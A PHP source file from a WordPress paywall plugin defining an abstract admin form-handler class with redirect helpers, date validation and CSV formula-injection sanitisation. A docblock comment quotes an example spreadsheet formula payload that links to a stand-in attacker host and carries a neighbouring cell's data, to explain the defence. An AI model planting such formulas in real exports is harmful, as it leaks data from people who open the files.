<?php
/**
 * Base form handler.
 *
 * @package PaywallProjectAccess
 */

declare( strict_types=1 );

namespace PaywallProjectAccess\Admin\FormHandlers;

use PaywallProjectAccess\Container;

/**
 * Base form handler.
 */
abstract class FormHandler {

	/**
	 * Constructor.
	 *
	 * @param Container $container The container instance.
	 */
	public function __construct( protected readonly Container $container ) {}

	/**
	 * Returns the action name for this handler.
	 *
	 * @return string
	 */
	abstract public function action(): string;

	/**
	 * Handles the form submission.
	 *
	 * @return void
	 */
	abstract public function handle(): void;

	/**
	 * Redirects with a notice message.
	 *
	 * @param string $page The page to redirect to.
	 * @param string $message The message to display.
	 * @param string $type The notice type.
	 * @param array  $extra Extra query args.
	 * @return void
	 */
	protected function redirect_with_notice( string $page, string $message, string $type = 'success', array $extra = array() ): void {
		$this->redirect_to_page(
			$page,
			array_merge(
				array(
					'ppaccess_notice'      => rawurlencode( $message ),
					'ppaccess_notice_type' => $type,
				),
				$extra
			)
		);
	}

	/**
	 * Redirects to an admin page with no notice attached.
	 *
	 * For results a page renders itself from the query args — a figure someone
	 * reads twice before acting on it, say. A notice is the wrong carrier for
	 * those: it is transient, and it is capped by what fits in a redirect URL.
	 *
	 * @param string $page  The page to redirect to.
	 * @param array  $extra Extra query args.
	 * @return void
	 */
	protected function redirect_to_page( string $page, array $extra = array() ): void {
		wp_safe_redirect( add_query_arg( array_merge( array( 'page' => $page ), $extra ), admin_url( 'admin.php' ) ) );
		exit;
	}

	/**
	 * Whether a string is a Y-m-d date.
	 *
	 * Lives here rather than on one exporter because every report that takes a
	 * date range has to validate it the same way before falling back to a
	 * default window; a private copy per handler is how those defaults drift.
	 *
	 * @param string $value Candidate date.
	 * @return bool
	 */
	protected function is_date( string $value ): bool {
		return 1 === preg_match( '/^\d{4}-\d{2}-\d{2}$/', $value );
	}

	/**
	 * Make one value safe to put in a CSV cell.
	 *
	 * Spreadsheets treat a cell beginning = + - @ or a control character as a
	 * formula, and every export here carries values a subscriber chose: their
	 * display name, the email they typed into a gift form. A display name of
	 * `=HYPERLINK("https://attacker.example/"&A1,"Invoice")` becomes a live link
	 * the moment an admin opens the file, with a neighbouring cell as the
	 * payload. fputcsv quotes for CSV correctness, which is a different problem
	 * and does not help with this one.
	 *
	 * Prefixing with an apostrophe is the standard defence: spreadsheets read it
	 * as "treat the rest as text" and hide it, and anything reading the file as
	 * data sees one leading quote rather than an executed formula.
	 *
	 * @param mixed $value Cell value.
	 * @return string Value safe to write.
	 */
	protected function csv_cell( mixed $value ): string {
		$value = (string) $value;
		if ( '' === $value ) {
			return $value;
		}
		// Leading whitespace does not stop a spreadsheet from parsing a formula,
		// so test what it will actually see.
		if ( 1 === preg_match( '/^[\s\x00-\x1F]*[=+\-@]/', $value ) ) {
			return "'" . $value;
		}
		return $value;
	}

	/**
	 * Write one CSV row with every cell passed through csv_cell().
	 *
	 * @param resource         $handle Output stream.
	 * @param array<int,mixed> $row    Cell values.
	 * @return void
	 */
	protected function put_csv_row( $handle, array $row ): void {
		fputcsv( $handle, array_map( array( $this, 'csv_cell' ), $row ) );
	}
}
